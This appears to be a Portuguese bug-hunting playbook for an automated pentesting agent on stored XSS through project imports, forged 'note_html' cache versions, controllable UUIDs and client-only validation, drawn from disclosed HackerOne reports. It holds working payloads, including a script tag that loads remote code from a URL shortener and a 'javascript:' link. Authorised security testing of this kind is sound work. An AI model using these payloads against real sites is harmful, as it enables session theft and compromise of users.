---
title: XSS — Importação, UUID e cache de HTML
tags: [xss, stored, import, uuid, slug, cache, note_html, client-side-validation]
upstream: hexbrainai.com (HackerOne #508184 GitLab, #1665658 GitLab, #249131 Upserve, #1930763 Reddit, #1321407 Localize)
---

# XSS — importação, UUID e cache de HTML

> Funcionalidades de **importação** (projeto/backup/JSON), **campos de
> identificador** (UUID/slug) e **caches de HTML renderizado** deixam gravar
> HTML/JS "pré-renderizado" que a app confia e serve sem re-sanitizar. Resultado:
> **Stored XSS** confiável.

## Quando usar

- Existe import de projeto/backup/JSON ou migração entre plataformas.
- Campos de identificador (`uuid`, `slug`, `id`) aparecem em HTML/JSON inline.
- Existe campo "título"/"nome" renderizado em vários lugares.
- Alguma validação parece existir **só no cliente**.

## 1. Import de projeto: `note_html` + versão de cache

O GitLab regenera `note_html` a partir de `note` **apenas** se
`note_html_invalidated?` retornar `true`. A checagem depende de:

- `changed_attributes` conter `note`/`author`/`project` — mas o import traz
  `author_id`/`project_id` (não batem), e `note_html` presente remove `note` das
  invalidações;
- `cached_markdown_version == latest_cached_markdown_version`.

O `latest_cached_markdown_version` era fixo (`917504`). Ao importar um
`project.json` com:

```json
"notes": [{
  "id": 1,
  "note": "interesting note here",
  "note_html": "<img src=\"test\" onerror=\"alert(93471)\"></img>html overwritten",
  "cached_markdown_version": 917504
}]
```

o HTML malicioso é preservado e renderizado na discussão/MR → Stored XSS.

> Ideia geral: em qualquer import, procure campos `*_html`, `rendered`,
> `cached_*`, `body_html` e versões/hashes que possam ser forjados para **pular a
> re-renderização**.

## 2. Metadados não sanitizados (label color)

O GitLab importava labels do GitHub **sem sanitizar a cor**. Criando um GitHub
falso (servidor dummy) que retorna uma cor maliciosa e importando via
`POST /api/v4/import/github`, o valor era injetado no HTML da lista de labels →
Stored XSS com bypass de CSP.

> Regra: em importação, **todos** os campos são atacante-controlados — inclusive
> os que "deveriam" ser cor, ícone, emoji, URL.

## 3. UUID / identificador controlável

O Upserve permitia criar o próprio `uuid` (com limite de caracteres, mas qualquer
caractere). O valor era refletido em JSON inline:

```js
YUI.namespace('Env.DATA').consumer = {"uuid":"INPUT","firstName":null,...}
```

Payload (dentro do limite, usando URL shortener):

```
uuid=</script><script src=//is.gd/z0i2sU>
```

Fecha o `<script>` e carrega script externo; o `</script>` final da linha original
"fecha" o resto. Técnicas úteis:

- `</script><script src=//curto.tld/x>` quando há limite de tamanho.
- Quebrar strings JSON/JS com `"` ou `</script>`.
- Campos `id`/`slug`/`token` exibidos em painéis admin.

## 4. Validação só no cliente (RichText / scheduled posts)

O Reddit validava links **apenas no cliente**. Interceptando a request de
"scheduled post" e trocando o link por `javascript:`:

```json
{"link":"javascript:alert(93471)"}
```

o link malicioso era salvo e, ao abrir "Editar", o clique executava. O HTML final
era regenerado (richtext → markdown → html), então a exploração acontecia **na
tela de edição** (admin/mod).

> Procure validações que existem só no front (JavaScript) e refaça a request sem
> elas.

## 5. Título/campo exibido em múltiplos lugares

Título de documento, nome de projeto, nome de pasta, "subject" de e-mail: são
gravados uma vez e renderizados em vários contextos (lista, preview, e-mail, PDF).
Um payload que funciona em **um** desses contextos já basta.

## Checklist

- [ ] Import de projeto/backup/JSON: campos `*_html`, `rendered`, `cached_*`,
  versões/hashes.
- [ ] Import de metadados (cor, ícone, emoji, URL) — sanitização?
- [ ] Campos de identificador (`uuid`, `slug`, `id`) refletidos em HTML/JS.
- [ ] Validações só no cliente (intercepte e remova).
- [ ] Campos exibidos em admin/e-mail/PDF (Blind XSS).
- [ ] Limites de tamanho + URL shortener.

## Evidência mínima (`record_finding`)

- `evidence`: o objeto importado (campo + valor) **e** o HTML renderizado com o
  payload.
- `control_evidence`: import do mesmo objeto com valor inócuo, mostrando o
  comportamento normal.
- `impact`: onde renderiza (discussão, label, painel admin) e o que permite.

## Cobertura (`record_coverage`)

- `import-html` — campo `*_html`/`cached_*` aceito?
- `import-metadata` — cor/ícone/emoji não sanitizados?
- `uuid` — identificador controlável refletido?
- `client-side` — validação contornada refazendo a request?

## Falsos positivos e kill signals

- HTML de import **regenerado** no servidor (sanitizado) → sem XSS.
- Campo `*_html` aceito mas renderizado como texto/`textContent`.
- UUID controlável mas exibido escapado em todos os contextos.
- Validação server-side também existe (a request falha ao remover o link).

## Orçamento e parada

- Import é a rota mais barata para stored XSS: comece por `*_html`/`cached_*`.
- Um campo que pule a re-renderização basta; não teste o objeto inteiro.
- Se o servidor sempre regenera/sanitiza, registre a limitação e siga para
  `xss-renderizadores-texto`.
